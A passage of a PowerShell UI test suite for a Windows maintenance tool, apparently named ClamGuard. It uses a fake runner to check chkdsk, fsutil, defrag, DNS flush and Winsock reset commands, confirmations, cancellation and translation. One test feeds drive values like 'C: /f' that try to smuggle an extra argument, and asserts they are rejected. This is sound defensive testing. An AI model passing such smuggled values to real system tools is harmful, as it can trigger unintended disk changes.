    $rxMf.ResidentRunningCheck = [Func[bool]]{ $false }

    # Cerrar sin residente, respuesta Si: cancela SFC y cierra.
    $script:rxMsgs.Clear(); $script:rxAnswer = [System.Windows.Forms.DialogResult]::Yes
    $ev = Invoke-RxClosing
    $rxCanceled = Wait-TpUntil { $rxRunner.SawCancel }
    Wait-ToolsIdle $rxTp
    Check 'Salir con SFC: cerrar sin residente con Si cancela SFC' ((-not $ev.Cancel) -and $script:rxMsgs.Count -eq 1 -and $rxCanceled -and [bool]$rxAllow.GetValue($rxMf) -and $rxTp.Sfc.ResultText -eq [ClamGuard.ToolParsers]::SummaryCanceled) "mensajes=$($script:rxMsgs.Count) cancelado=$rxCanceled"
    $rxAllow.SetValue($rxMf, $false)

    # Escape con Si: cancela.
    $rxStarted = Start-RxSfc
    $script:rxPageMsgs.Clear(); $script:rxPageAnswer = [System.Windows.Forms.DialogResult]::Yes
    $rxEsc.Invoke($rxMf, [object[]]@([System.Windows.Forms.KeyEventArgs]::new([System.Windows.Forms.Keys]::Escape)))
    $rxCanceled = Wait-TpUntil { $rxRunner.SawCancel }
    Wait-ToolsIdle $rxTp
    Check 'Salir con SFC: Escape con Si cancela SFC' ($rxStarted -and $script:rxPageMsgs.Count -eq 1 -and $rxCanceled -and -not $rxTp.ToolRunning)

    # Salir desde la bandeja con el residente activo: Si a la tarea y Cancelar al residente no cancela SFC.
    $rxStarted = Start-RxSfc
    $rxMf.ResidentRunningCheck = [Func[bool]]{ $true }
    $script:rxMsgs.Clear()
    $rxMf.Ask = [Func[string, string, System.Windows.Forms.MessageBoxButtons, System.Windows.Forms.MessageBoxIcon, System.Windows.Forms.DialogResult]]{ param($t, $c, $b, $i) [void]$script:rxMsgs.Add([string]$b); if ($b -eq [System.Windows.Forms.MessageBoxButtons]::YesNoCancel) { [System.Windows.Forms.DialogResult]::Cancel } else { [System.Windows.Forms.DialogResult]::Yes } }
    $null = $mfType.GetMethod('TrayExit', $npi).Invoke($rxMf, @())
    $rxStill = Wait-TpUntil { $script:rxMsgs.Count -ge 2 }
    Start-Sleep -Milliseconds 200; [System.Windows.Forms.Application]::DoEvents()
    Check 'Salir con SFC: Salir de la bandeja y Cancelar en la pregunta del residente deja SFC en marcha' ($rxStarted -and $rxStill -and $rxTp.Sfc.Running -and -not $rxRunner.SawCancel -and -not [bool]$rxAllow.GetValue($rxMf)) "preguntas=$($script:rxMsgs -join ',') sfc=$($rxTp.Sfc.Running)"
    $rxMf.ResidentRunningCheck = [Func[bool]]{ $false }
    $rxMf.Ask = [Func[string, string, System.Windows.Forms.MessageBoxButtons, System.Windows.Forms.MessageBoxIcon, System.Windows.Forms.DialogResult]]{ param($t, $c, $b, $i) [void]$script:rxMsgs.Add([string]$t); $script:rxAnswer }
    $rxTp.CancelAction() | Out-Null
    Wait-ToolsIdle $rxTp

    # Salir desde la bandeja sin residente: pregunta y con Si cancela SFC.
    $rxStarted = Start-RxSfc
    $script:rxMsgs.Clear(); $script:rxAnswer = [System.Windows.Forms.DialogResult]::Yes
    $null = $mfType.GetMethod('TrayExit', $npi).Invoke($rxMf, @())
    $rxCanceled = Wait-TpUntil { $rxRunner.SawCancel }
    Check 'Salir con SFC: Salir de la bandeja pregunta y con Si cancela SFC' ($rxStarted -and $script:rxMsgs.Count -ge 1 -and $script:rxMsgs[0].Contains('se cancelar') -and $rxCanceled) "mensajes=$($script:rxMsgs -join ' | ')"
} catch {
    Check 'Salir con SFC: las pruebas se ejecutan sin errores' $false $_.Exception.Message
} finally {
    if ($rxGate -ne $null) { [void]$rxGate.Set() }
    if ($rxMf -ne $null) { $rxMf.Dispose() }
}

# Tarjetas Disco y Red: comandos exactos con un ejecutor falso y una lista de unidades sustituible.
Add-Type -ReferencedAssemblies $refDll -TypeDefinition @"
using System;
using System.Collections.Generic;
public static class CgDiskFakes
{
    public static volatile int MediaCalls;
    public static ClamGuard.ToolDrive Drive(string letter, string label, string format, long size, string media)
    {
        ClamGuard.ToolDrive d = new ClamGuard.ToolDrive();
        d.Letter = letter; d.Label = label; d.Format = format; d.SizeBytes = size; d.MediaType = media;
        return d;
    }
    public static Func<IList<ClamGuard.ToolDrive>> Drives(params ClamGuard.ToolDrive[] drives)
    {
        return delegate { return new List<ClamGuard.ToolDrive>(drives); };
    }
    public static Func<IDictionary<string, string>> Media(string letter, string type)
    {
        return delegate
        {
            MediaCalls++;
            Dictionary<string, string> map = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
            map[letter] = type;
            return map;
        };
    }
}
"@

$dkForm = $null
$dkGate = $null
Remove-Item ([ClamGuard.AppPaths]::ToolResultsFile) -Force -ErrorAction SilentlyContinue
try {
    $TPk = [ClamGuard.ToolParsers]
    $dkRunner = New-Object CgFakeToolRunner
    $dkForm = New-Object System.Windows.Forms.Form
    $dkForm.ClientSize = New-Object System.Drawing.Size 1000, 760
    $dk = New-Object ClamGuard.ToolsPage -ArgumentList $dkRunner, ([CgFakeCleanup]::Factory((New-CgRoots)))
    $dk.Dock = [System.Windows.Forms.DockStyle]::Fill
    $dkForm.Controls.Add($dk)
    $null = $dk.Handle
    foreach ($c in (Get-Descendants $dk)) { $null = $c.Handle }
    $dk.Ask = $tpAsk
    $dk.ShowReport = [Action[string, string]]{ param($t, $x) }
    [CgDiskFakes]::MediaCalls = 0
    $dk.MediaTypeSource = [CgDiskFakes]::Media('C:', 'SSD')
    $dk.DriveSource = [CgDiskFakes]::Drives(([CgDiskFakes]::Drive('C:', 'Windows', 'NTFS', 512000000000, '')), ([CgDiskFakes]::Drive('D:', 'Datos', 'FAT32', 32000000000, '')), ([CgDiskFakes]::Drive('E:', '', 'NTFS', 1000000000000, 'HDD')))
    $dk.OnPageShown()
    $dkCards = @(Get-Descendants $dk | Where-Object { $_ -is [ClamGuard.SectionCard] } | ForEach-Object { $_.Title })
    $dkSsd = Wait-TpUntil { $dk.DriveList.Items.Count -eq 3 -and ([string]$dk.DriveList.Items[0]).Contains('SSD') }
    Check 'Disco: tarjetas Disco y Red con la lista de unidades sustituible' (($dkCards -contains 'Disco') -and ($dkCards -contains 'Red') -and $dk.DriveList.Items.Count -eq 3 -and $dk.SelectedDrive.Letter -eq 'C:') ($dkCards -join ',')
    Check 'Disco: el tipo SSD o HDD se muestra si se conoce y nada si no' ($dkSsd -and ([string]$dk.DriveList.Items[2]).Contains('HDD') -and -not ([string]$dk.DriveList.Items[1]).Contains('SSD') -and -not ([string]$dk.DriveList.Items[1]).Contains('HDD') -and [CgDiskFakes]::MediaCalls -ge 1) (($dk.DriveList.Items | ForEach-Object { [string]$_ }) -join ' | ')

    # Unidad que no es NTFS: Comprobar errores desactivado con su texto; Optimizar sigue disponible.
    $null = $dk.SelectDrive('D:')
    Check 'Disco: en una unidad que no es NTFS Comprobar errores se desactiva' ($dk.SelectedDrive.Letter -eq 'D:' -and -not $dk.Chkdsk.Button.Enabled -and $dk.Chkdsk.Button.Text -eq 'Solo unidades NTFS' -and $dk.Defrag.Button.Enabled -and -not (Test-OwnVisible $dk.OfflineRepairButton)) "texto=$($dk.Chkdsk.Button.Text)"
    $null = $dk.SelectDrive('C:')
    Check 'Disco: en NTFS Comprobar errores esta disponible' ($dk.Chkdsk.Button.Enabled -and $dk.Chkdsk.Button.Text -eq 'Comprobar errores') "texto=$($dk.Chkdsk.Button.Text)"

    # chkdsk sin problemas: no se propone reparar al reiniciar.
    $dkRunner.Lines = @('Stage 1: Examining basic file system structure ...', 'Progress: 10 of 100 done; Stage: 10%; Total: 30%; ETA: 0:00:10')
    $dkRunner.LinesAfter = @()
    $dkRunner.Output = "Windows has scanned the file system and found no problems.`r`nNo further action is required."
    $dkRunner.ExitCode = 0
    Set-UiContext
    $onClick.Invoke($dk.Chkdsk.Button, @([EventArgs]::Empty))
    Wait-ToolsIdle $dk
    $dkWhen = [DateTime]::MinValue; $dkSaved = $null
    $dkOk = [ClamGuard.ToolResultStore]::TryGet('chkdsk', [ref]$dkWhen, [ref]$dkSaved)
    Check 'Disco: chkdsk.exe C: /scan' ($dkRunner.History.Count -eq 1 -and $dkRunner.History[0] -eq 'chkdsk.exe C: /scan' -and $dkRunner.LastTimeout -ge 3600000) ($dkRunner.History -join ' | ')
    Check 'Disco: chkdsk sin problemas no ofrece Reparar al reiniciar' ($dk.Chkdsk.ResultText.Contains($TPk::ChkdskOk) -and $dk.Chkdsk.ResultText.StartsWith('Unidad C ') -and -not (Test-OwnVisible $dk.OfflineRepairButton) -and $dkOk -and $dkSaved -eq $TPk::ChkdskOk) "res=$($dk.Chkdsk.ResultText)"

    # chkdsk con problemas que hay que reparar sin conexion.
    $dkRunner.Output = "Windows has scanned the file system and found problems.`r`nRun CHKDSK with the /spotfix option to fix the problems."
    $dkRunner.ExitCode = 3
    Set-UiContext
    $onClick.Invoke($dk.Chkdsk.Button, @([EventArgs]::Empty))
    Wait-ToolsIdle $dk
    Check 'Disco: con NeedsOfflineRepair aparece Reparar al reiniciar' ($dk.Chkdsk.ResultText.Contains($TPk::ChkdskOffline) -and (Test-OwnVisible $dk.OfflineRepairButton) -and $dk.OfflineRepairButton.Enabled -and $dk.OfflineRepairButton.Text -eq 'Reparar al reiniciar') "res=$($dk.Chkdsk.ResultText)"
    $null = $dk.SelectDrive('E:')
    $dkOtherDrive = Test-OwnVisible $dk.OfflineRepairButton
    $null = $dk.SelectDrive('C:')
    Check 'Disco: Reparar al reiniciar solo para la unidad comprobada' ((-not $dkOtherDrive) -and (Test-OwnVisible $dk.OfflineRepairButton))

    # Ask responde No: no se ejecuta fsutil.
    $script:tpAsks.Clear(); $script:tpAnswer = $tpNo
    $dkBefore = $dkRunner.History.Count
    $onClick.Invoke($dk.OfflineRepairButton, @([EventArgs]::Empty))
    Wait-ToolsIdle $dk
    Check 'Disco: con No no se ejecuta fsutil' ($script:tpAsks.Count -eq 1 -and $dkRunner.History.Count -eq $dkBefore -and $script:tpAsks[0].Contains('unidad C ') -and (Test-OwnVisible $dk.OfflineRepairButton)) "preguntas=$($script:tpAsks -join ' | ')"

    # fsutil que falla: se muestra el error y se puede volver a intentar.
    $script:tpAsks.Clear(); $script:tpAnswer = $tpYes
    $dkRunner.Lines = @(); $dkRunner.Output = 'Error:  Access is denied.'; $dkRunner.ExitCode = 1
    Set-UiContext
    $onClick.Invoke($dk.OfflineRepairButton, @([EventArgs]::Empty))
    Wait-ToolsIdle $dk
    Check 'Disco: fsutil que falla muestra el error' ($dkRunner.History[$dkRunner.History.Count - 1] -eq 'fsutil.exe dirty set C:' -and $dk.Chkdsk.ResultText.Contains((Es 'No se pudo programar la reparaci{o}n')) -and (Test-OwnVisible $dk.OfflineRepairButton)) "res=$($dk.Chkdsk.ResultText)"

    # Ask responde Si: fsutil dirty set C:.
    $script:tpAsks.Clear(); $script:tpAnswer = $tpYes
    $dkRunner.Output = 'Volume - C: is now marked as dirty'; $dkRunner.ExitCode = 0
    Set-UiContext
    $onClick.Invoke($dk.OfflineRepairButton, @([EventArgs]::Empty))
    Wait-ToolsIdle $dk
    Check 'Disco: con Si fsutil.exe dirty set C: y aviso del reinicio' ($script:tpAsks.Count -eq 1 -and $dkRunner.History[$dkRunner.History.Count - 1] -eq 'fsutil.exe dirty set C:' -and $dk.Chkdsk.ResultText.Contains((Es 'La reparaci{o}n se har{a} la pr{o}xima vez que reinicies el equipo.')) -and -not (Test-OwnVisible $dk.OfflineRepairButton)) "res=$($dk.Chkdsk.ResultText) llamadas=$($dkRunner.History -join ' | ')"
    $dkOk = [ClamGuard.ToolResultStore]::TryGet('chkdsk', [ref]$dkWhen, [ref]$dkSaved)
    Check 'Disco: fsutil no sustituye el resultado guardado de chkdsk' ($dkOk -and $dkSaved -eq $TPk::ChkdskOffline) "$dkSaved"

    # Optimizar unidad: defrag E: /O con progreso, se puede cancelar.
    $null = $dk.SelectDrive('E:')
    $dkGate = New-Object System.Threading.ManualResetEvent $false
    $dkRunner.Gate = $dkGate
    $dkRunner.Lines = @('Invoking defragmentation on (E:)...', 'Pre-Optimization: 10% complete...')
    $dkRunner.LinesAfter = @('Pre-Optimization: 100% complete...')
    $dkRunner.Output = 'The operation completed successfully.'
    $dkRunner.ExitCode = 0
    Set-UiContext
    $onClick.Invoke($dk.Defrag.Button, @([EventArgs]::Empty))
    $dkMid = Wait-TpUntil { $dk.Defrag.Percent -eq 10 }
    Check 'Disco: defrag.exe E: /O con progreso' ($dkMid -and $dkRunner.History[$dkRunner.History.Count - 1] -eq 'defrag.exe E: /O' -and $dk.Defrag.StatusText.Contains('10 %') -and $dk.Defrag.StatusText.Contains('unidad E')) "estado=$($dk.Defrag.StatusText) llamadas=$($dkRunner.History -join ' | ')"
    Check 'Disco: con defrag en marcha todo lo demas espera y se puede cancelar' ($dk.ToolRunning -and $dk.CanCancelAction -and -not $dk.BlocksExit -and (Test-OwnVisible $dk.Defrag.CancelButton) -and -not $dk.Chkdsk.Button.Enabled -and -not $dk.Dns.Button.Enabled -and -not $dk.Winsock.Button.Enabled -and -not $dk.Sfc.Button.Enabled -and -not $dk.DriveList.Enabled -and $dk.Summary.Pill.Text -eq ('Trabajando' + $tpWorking)) "pill=$($dk.Summary.Pill.Text)"
    [void]$dkGate.Set()
    Wait-ToolsIdle $dk
    $dkOk = [ClamGuard.ToolResultStore]::TryGet('defrag', [ref]$dkWhen, [ref]$dkSaved)
    Check 'Disco: defrag termina con el resultado de Generic y se guarda' ($dk.Defrag.ResultText.Contains($TPk::GenericOk) -and $dk.Defrag.ResultText.StartsWith('Unidad E ') -and $dk.Defrag.Percent -eq 100 -and $dkOk -and $dkSaved -eq $TPk::GenericOk -and $dk.DriveList.Enabled) "res=$($dk.Defrag.ResultText)"
    $dkGate.Reset()
    Set-UiContext
    $onClick.Invoke($dk.Defrag.Button, @([EventArgs]::Empty))
    [void](Wait-TpUntil { $dk.Defrag.Percent -eq 10 })
    $onClick.Invoke($dk.Defrag.CancelButton, @([EventArgs]::Empty))
    Wait-ToolsIdle $dk
    Check 'Disco: Cancelar detiene defrag' ($dkRunner.SawCancel -and $dk.Defrag.ResultText.Contains($TPk::SummaryCanceled) -and -not $dk.ToolRunning) "res=$($dk.Defrag.ResultText)"

    # Red: vaciar la cache DNS (instantaneo, sin Cancelar).
    $dkGate.Reset()
    $dkRunner.Lines = @(); $dkRunner.LinesAfter = @()
    $dkRunner.Output = 'Successfully flushed the DNS Resolver Cache.'
    Set-UiContext
    $onClick.Invoke($dk.Dns.Button, @([EventArgs]::Empty))
    [void](Wait-TpUntil { $dk.Dns.Running })
    Check 'Red: ipconfig.exe /flushdns sin boton Cancelar' ($dkRunner.History[$dkRunner.History.Count - 1] -eq 'ipconfig.exe /flushdns' -and $dk.Dns.Running -and -not (Test-OwnVisible $dk.Dns.CancelButton) -and -not $dk.CanCancelAction -and $dk.BlocksExit) ($dkRunner.History -join ' | ')
    [void]$dkGate.Set()
    $dkRunner.Gate = $null
    Wait-ToolsIdle $dk
    $dkOk = [ClamGuard.ToolResultStore]::TryGet('dns', [ref]$dkWhen, [ref]$dkSaved)
    Check 'Red: la cache DNS muestra su resultado y se guarda' ($dk.Dns.ResultText -eq $TPk::GenericOk -and $dkOk -and -not $dk.BlocksExit) "res=$($dk.Dns.ResultText)"

    # Red: Winsock pide confirmacion; con No no se ejecuta netsh.
    $script:tpAsks.Clear(); $script:tpAnswer = $tpNo
    $dkBefore = $dkRunner.History.Count
    $onClick.Invoke($dk.Winsock.Button, @([EventArgs]::Empty))
    Wait-ToolsIdle $dk
    Check 'Red: con No no se ejecuta netsh' ($script:tpAsks.Count -eq 1 -and $script:tpAsks[0].Contains('reiniciar') -and $dkRunner.History.Count -eq $dkBefore -and $dk.Winsock.ResultText -eq '') "preguntas=$($script:tpAsks -join ' | ')"
    $script:tpAsks.Clear(); $script:tpAnswer = $tpYes
    $dkRunner.Output = 'Sucessfully reset the Winsock Catalog.'
    Set-UiContext
    $onClick.Invoke($dk.Winsock.Button, @([EventArgs]::Empty))
    Wait-ToolsIdle $dk
    $dkOk = [ClamGuard.ToolResultStore]::TryGet('winsock', [ref]$dkWhen, [ref]$dkSaved)
    Check 'Red: con Si netsh.exe winsock reset y aviso de reinicio' ($script:tpAsks.Count -eq 1 -and $dkRunner.History[$dkRunner.History.Count - 1] -eq 'netsh.exe winsock reset' -and $dk.Winsock.ResultText -eq $TPk::GenericOk -and $dk.Winsock.HintText -eq 'Reinicia el equipo para completar el cambio.' -and (Test-OwnVisible $dk.Winsock.HintLabel) -and $dkOk) "pista=$($dk.Winsock.HintText) llamadas=$($dkRunner.History -join ' | ')"
    $dkAll = @($dkRunner.History | ForEach-Object { ($_ -split ' ')[0].ToLowerInvariant() } | Sort-Object -Unique)
    Check 'Disco y Red: solo se ejecutaron los comandos esperados' (@($dkAll | Where-Object { @('chkdsk.exe', 'fsutil.exe', 'defrag.exe', 'ipconfig.exe', 'netsh.exe') -notcontains $_ }).Count -eq 0) ($dkAll -join ',')

    $dkForm.Scale((New-Object System.Drawing.SizeF 1.5, 1.5))
    $dkForm.PerformLayout()
    $dkOverflow = New-Object System.Collections.ArrayList
    foreach ($card in @(Get-Descendants $dk | Where-Object { $_ -is [ClamGuard.SectionCard] })) { foreach ($o in (Get-CardOverflow $card)) { [void]$dkOverflow.Add($card.Title + ': ' + $o) } }
    Check 'Disco y Red: nada se sale de su tarjeta al 150 %' ($dkOverflow.Count -eq 0) ((($dkOverflow | Select-Object -First 3) -join ' / '))
} catch {
    Check 'Disco y Red: las pruebas se ejecutan sin errores' $false $_.Exception.Message
} finally {
    if ($dkGate -ne $null) { [void]$dkGate.Set() }
    if ($dkForm -ne $null) { $dkForm.Dispose() }
    Remove-Item ([ClamGuard.AppPaths]::ToolResultsFile) -Force -ErrorAction SilentlyContinue
}

# Disco y Red en ingles: ningun texto visible en espanol.
$dkEnForm = $null
try {
    [ClamGuard.L10n]::Load('en')
    $dkEnRunner = New-Object CgFakeToolRunner
    $dkEnForm = New-Object System.Windows.Forms.Form
    $dkEnForm.ClientSize = New-Object System.Drawing.Size 1000, 760
    $dkEn = New-Object ClamGuard.ToolsPage -ArgumentList $dkEnRunner, ([CgFakeCleanup]::Factory((New-CgRoots)))
    $dkEn.Dock = [System.Windows.Forms.DockStyle]::Fill
    $dkEnForm.Controls.Add($dkEn)
    $null = $dkEn.Handle
    foreach ($c in (Get-Descendants $dkEn)) { $null = $c.Handle }
    $dkEn.MediaTypeSource = [CgDiskFakes]::Media('C:', 'SSD')
    $dkEn.DriveSource = [CgDiskFakes]::Drives(([CgDiskFakes]::Drive('C:', 'Windows', 'NTFS', 512000000000, '')), ([CgDiskFakes]::Drive('D:', '', 'exFAT', 64000000000, '')))
    [ClamGuard.L10n]::Apply($dkEnForm)
    $dkEn.Ask = $tpAsk
    $dkEn.ShowReport = [Action[string, string]]{ param($t, $x) }
    $dkEn.OnPageShown()
    $dkTexts = New-Object System.Collections.ArrayList
    function Add-DkTexts($page) {
        foreach ($c in (Get-Descendants $page)) {
            if ($c -is [System.Windows.Forms.TextBoxBase] -or $c -is [System.Windows.Forms.ListView]) { continue }
            [void]$dkTexts.Add([string]$c.Text)
        }
        foreach ($i in $page.DriveList.Items) { [void]$dkTexts.Add([string]$i) }
        foreach ($t in @($page.Chkdsk, $page.Defrag, $page.Dns, $page.Winsock)) { [void]$dkTexts.Add($t.Title); [void]$dkTexts.Add($t.LastText); [void]$dkTexts.Add($t.StatusText); [void]$dkTexts.Add($t.ResultText); [void]$dkTexts.Add($t.HintText); [void]$dkTexts.Add($t.Button.Text) }
        [void]$dkTexts.Add($page.Summary.Pill.Text)
        [void]$dkTexts.Add($page.OfflineRepairButton.Text)
    }
    Add-DkTexts $dkEn
    $null = $dkEn.SelectDrive('D:')
    Add-DkTexts $dkEn
    $null = $dkEn.SelectDrive('C:')
    $dkEnRunner.Output = "Windows has scanned the file system and found problems.`r`nRun CHKDSK with the /spotfix option to fix the problems."
    $dkEnRunner.ExitCode = 3
    Set-UiContext
    $onClick.Invoke($dkEn.Chkdsk.Button, @([EventArgs]::Empty))
    Wait-ToolsIdle $dkEn
    Add-DkTexts $dkEn
    $script:tpAsks.Clear(); $script:tpAnswer = $tpYes
    $dkEnRunner.ExitCode = 0
    Set-UiContext
    $onClick.Invoke($dkEn.OfflineRepairButton, @([EventArgs]::Empty))
    Wait-ToolsIdle $dkEn
    Add-DkTexts $dkEn
    $dkEnGate = New-Object System.Threading.ManualResetEvent $false
    $dkEnRunner.Gate = $dkEnGate
    $dkEnRunner.Lines = @('Pre-Optimization: 10% complete...')
    Set-UiContext
    $onClick.Invoke($dkEn.Defrag.Button, @([EventArgs]::Empty))
    [void](Wait-TpUntil { $dkEn.Defrag.Percent -eq 10 })
    Add-DkTexts $dkEn
    [void]$dkEnGate.Set()
    $dkEnRunner.Gate = $null
    Wait-ToolsIdle $dkEn
    Set-UiContext
    $onClick.Invoke($dkEn.Dns.Button, @([EventArgs]::Empty))
    Wait-ToolsIdle $dkEn
    Set-UiContext
    $onClick.Invoke($dkEn.Winsock.Button, @([EventArgs]::Empty))
    Wait-ToolsIdle $dkEn
    Add-DkTexts $dkEn
    foreach ($q in $script:tpAsks) { [void]$dkTexts.Add([string]$q) }
    $dkSpanish = @('Disco', 'Red', 'Unidad', 'Listo', 'Cancelar')
    $dkUntranslated = New-Object System.Collections.ArrayList
    foreach ($t in $dkTexts) {
        if ([string]::IsNullOrEmpty($t)) { continue }
        if ($t.IndexOfAny($accents) -ge 0 -or $dkSpanish -contains $t -or $t.Contains('Comprobar') -or $t.Contains('Optimizar') -or $t.Contains('Solo unidades') -or $t.Contains('Reinicia') -or $t.Contains('Reparar') -or $t.Contains('Vaciar') -or $t.Contains('Restablecer') -or $t.Contains('vez') -or $t.Contains('detalles')) { [void]$dkUntranslated.Add($t) }
    }
    Check 'Disco y Red: todo traducido al ingles' ($dkUntranslated.Count -eq 0 -and $dkTexts.Count -gt 40 -and $script:tpAsks.Count -eq 2 -and $dkEn.Winsock.HintText.Length -gt 0) ("textos=$($dkTexts.Count) sin traducir: " + (($dkUntranslated | Select-Object -First 4) -join ' / '))
} catch {
    Check 'Disco y Red: la prueba en ingles se ejecuta sin errores' $false $_.Exception.Message
} finally {
    if ($dkEnForm -ne $null) { $dkEnForm.Dispose() }
    [ClamGuard.L10n]::Load('es-ES')
    Remove-Item ([ClamGuard.AppPaths]::ToolResultsFile) -Force -ErrorAction SilentlyContinue
}

# Ajustes finales: letra de unidad, confirmacion, seleccion durante SFC, resultado por unidad y fila atascada.
$fxForm = $null
$fxGate = $null
Remove-Item ([ClamGuard.AppPaths]::ToolResultsFile) -Force -ErrorAction SilentlyContinue
try {
    $TPk = [ClamGuard.ToolParsers]
    $TPg = [ClamGuard.ToolsPage]
    Check 'Herramientas: IsDriveLetter solo acepta X:' ($TPg::IsDriveLetter('C:') -and $TPg::IsDriveLetter('d:') -and -not $TPg::IsDriveLetter('C:\') -and -not $TPg::IsDriveLetter('C: /f') -and -not $TPg::IsDriveLetter('CC:') -and -not $TPg::IsDriveLetter('1:') -and -not $TPg::IsDriveLetter('') -and -not $TPg::IsDriveLetter($null) -and -not $TPg::IsDriveLetter("C:`n"))
    $fxRunner = New-Object CgFakeToolRunner
    $fxForm = New-Object System.Windows.Forms.Form
    $fxForm.ClientSize = New-Object System.Drawing.Size 1000, 760
    $fx = New-Object ClamGuard.ToolsPage -ArgumentList $fxRunner, ([CgFakeCleanup]::Factory((New-CgRoots)))
    $fx.Dock = [System.Windows.Forms.DockStyle]::Fill
    $fxForm.Controls.Add($fx)
    $null = $fx.Handle
    foreach ($c in (Get-Descendants $fx)) { $null = $c.Handle }
    $fx.Ask = $tpAsk
    $fx.ShowReport = [Action[string, string]]{ param($t, $x) }
    $fx.MediaTypeSource = $null

    # Una letra que no es X: no llega nunca a chkdsk, fsutil ni defrag.
    $fx.DriveSource = [CgDiskFakes]::Drives(([CgDiskFakes]::Drive('C: /f', 'Mala', 'NTFS', 1000, 'SSD')))
    $fx.OnPageShown()
    Set-UiContext
    $onClick.Invoke($fx.Chkdsk.Button, @([EventArgs]::Empty))
    $onClick.Invoke($fx.Defrag.Button, @([EventArgs]::Empty))
    Wait-ToolsIdle $fx
    Check 'Herramientas: con una letra de unidad no valida no se ejecuta nada' ($fxRunner.Calls -eq 0 -and -not $fx.ToolRunning) ($fxRunner.History -join ' | ')

    # Resultado de chkdsk por unidad: otra unidad no muestra el de C.
    $fx.DriveSource = [CgDiskFakes]::Drives(([CgDiskFakes]::Drive('C:', 'Windows', 'NTFS', 1000, 'SSD')), ([CgDiskFakes]::Drive('E:', '', 'NTFS', 2000, 'HDD')))
    $null = $fx.SelectDrive('C:')
    $fxRunner.Output = "Windows has scanned the file system and found no problems.`r`nNo further action is required."
    $fxRunner.ExitCode = 0
    Set-UiContext
    $onClick.Invoke($fx.Chkdsk.Button, @([EventArgs]::Empty))
    Wait-ToolsIdle $fx
    $fxC = $fx.Chkdsk.ResultText
    $null = $fx.SelectDrive('E:')
    $fxE = $fx.Chkdsk.ResultText; $fxELast = $fx.Chkdsk.LastText
    $null = $fx.SelectDrive('C:')
    Check 'Herramientas: el resultado de chkdsk es de su unidad' ($fxC.StartsWith('Unidad C ') -and $fxE -eq '' -and $fxELast -eq (Es 'A{u}n no se ha comprobado esta unidad.') -and $fx.Chkdsk.ResultText -eq $fxC) "C=$fxC E=$fxE ultimo=$fxELast"
    $fx.Dispose(); $fxForm.Controls.Clear()
    $fx = New-Object ClamGuard.ToolsPage -ArgumentList $fxRunner, ([CgFakeCleanup]::Factory((New-CgRoots)))
    $fx.Dock = [System.Windows.Forms.DockStyle]::Fill
    $fxForm.Controls.Add($fx)
    $null = $fx.Handle
    foreach ($c in (Get-Descendants $fx)) { $null = $c.Handle }
    $fx.Ask = $tpAsk
    $fx.ShowReport = [Action[string, string]]{ param($t, $x) }
    $fx.MediaTypeSource = $null
    $fx.DriveSource = [CgDiskFakes]::Drives(([CgDiskFakes]::Drive('C:', 'Windows', 'NTFS', 1000, 'SSD')), ([CgDiskFakes]::Drive('E:', '', 'NTFS', 2000, 'HDD')))
    $fx.OnPageShown()
    $fxCLast = $fx.Chkdsk.LastText
    $null = $fx.SelectDrive('E:')
    Check 'Herramientas: la ultima vez de chkdsk se guarda por unidad' ($fxCLast.Contains($TPk::ChkdskOk) -and $fx.Chkdsk.LastText -eq (Es 'A{u}n no se ha comprobado esta unidad.') -and $fx.Defrag.LastText -eq (Es 'A{u}n no se ha optimizado esta unidad.')) "C=$fxCLast E=$($fx.Chkdsk.LastText) defrag=$($fx.Defrag.LastText)"
    $null = $fx.SelectDrive('C:')

    # La confirmacion de la limpieza da una cantidad aproximada.
    $fxCats = New-Object 'System.Collections.Generic.List[ClamGuard.CleanupCategory]'
    foreach ($k in @([ClamGuard.CleanupKind]::WindowsTemp, [ClamGuard.CleanupKind]::UserTemp)) {
        $cat = New-Object ClamGuard.CleanupCategory
        $cat.Kind = $k; $cat.Title = [ClamGuard.CleanupEngine]::TitleFor($k); $cat.Bytes = 2048; $cat.Files = 1
        $fxCats.Add($cat)
    }
    $fx.ShowCategories($fxCats)
    $script:tpAsks.Clear(); $script:tpAnswer = $tpNo
    $onClick.Invoke($fx.CleanButton, @([EventArgs]::Empty))
    Check 'Herramientas: la confirmacion dice unos X' ($script:tpAsks.Count -eq 1 -and $script:tpAsks[0].StartsWith((Es 'Se borrar{a}n unos ') + [ClamGuard.ClamAv]::FormatBytes(4096))) ($script:tpAsks -join ' | ')

    # Con SFC en marcha la seleccion de la limpieza se puede cambiar.
    $fxGate = New-Object System.Threading.ManualResetEvent $false
    $fxRunner.Gate = $fxGate
    $fxRunner.Lines = @('Verification 10% complete.'); $fxRunner.LinesAfter = @()
    $fxRunner.Output = 'Windows Resource Protection did not find any integrity violations.'
    Set-UiContext
    $onClick.Invoke($fx.Sfc.Button, @([EventArgs]::Empty))
    [void](Wait-TpUntil { $fx.Sfc.Percent -eq 10 })
    $fxItem = $fx.CleanupList.Items[0]
    $fxItem.Checked = $false
    Check 'Herramientas: con SFC en marcha se puede cambiar la seleccion de la limpieza' ($fx.Sfc.Running -and -not $fxItem.Checked -and $fx.CleanupStatus.Contains('1 ') -and -not $fx.CleanButton.Enabled) "estado=$($fx.CleanupStatus)"
    $fxItem.Checked = $true

    # Si la ventana de la pagina no existe cuando SFC termina, la fila no se queda en marcha.
    $fxRunner.Done = $false
    $fx.GetType().GetMethod('DestroyHandle', $npi).Invoke($fx, @())
    [void]$fxGate.Set()
    [void](Wait-TpUntil { $fxRunner.Done })
    Start-Sleep -Milliseconds 300
    $fxStuck = $fx.Sfc.Running
    $null = $fx.Handle
    $fx.OnPageShown()
    [void](Wait-TpUntil { -not $fx.ToolRunning })
    Check 'Herramientas: una herramienta que termina sin ventana se cierra al volver a la pagina' ($fxStuck -and -not $fx.Sfc.Running -and -not $fx.ToolRunning -and $fx.Sfc.ResultText -eq $TPk::SfcOk -and $fx.Chkdsk.Button.Enabled) "atascada=$fxStuck res=$($fx.Sfc.ResultText)"

    # Una herramienta que supera su tiempo maximo lo dice con su propio resumen.
    $fxRunner.Gate = $null; $fxRunner.Lines = @(); $fxRunner.TimedOut = $true; $fxRunner.ExitCode = -1; $fxRunner.Output = ''
    Set-UiContext
    $onClick.Invoke($fx.Dns.Button, @([EventArgs]::Empty))
    Wait-ToolsIdle $fx
    $fxRunner.TimedOut = $false
    Check 'Herramientas: una herramienta que tarda demasiado dice que se detuvo' ($fx.Dns.ResultText -eq (Es 'Se detuvo porque tard{o} demasiado.')) "res=$($fx.Dns.ResultText)"
} catch {
    Check 'Herramientas: las pruebas de ajustes finales se ejecutan sin errores' $false $_.Exception.Message
} finally {
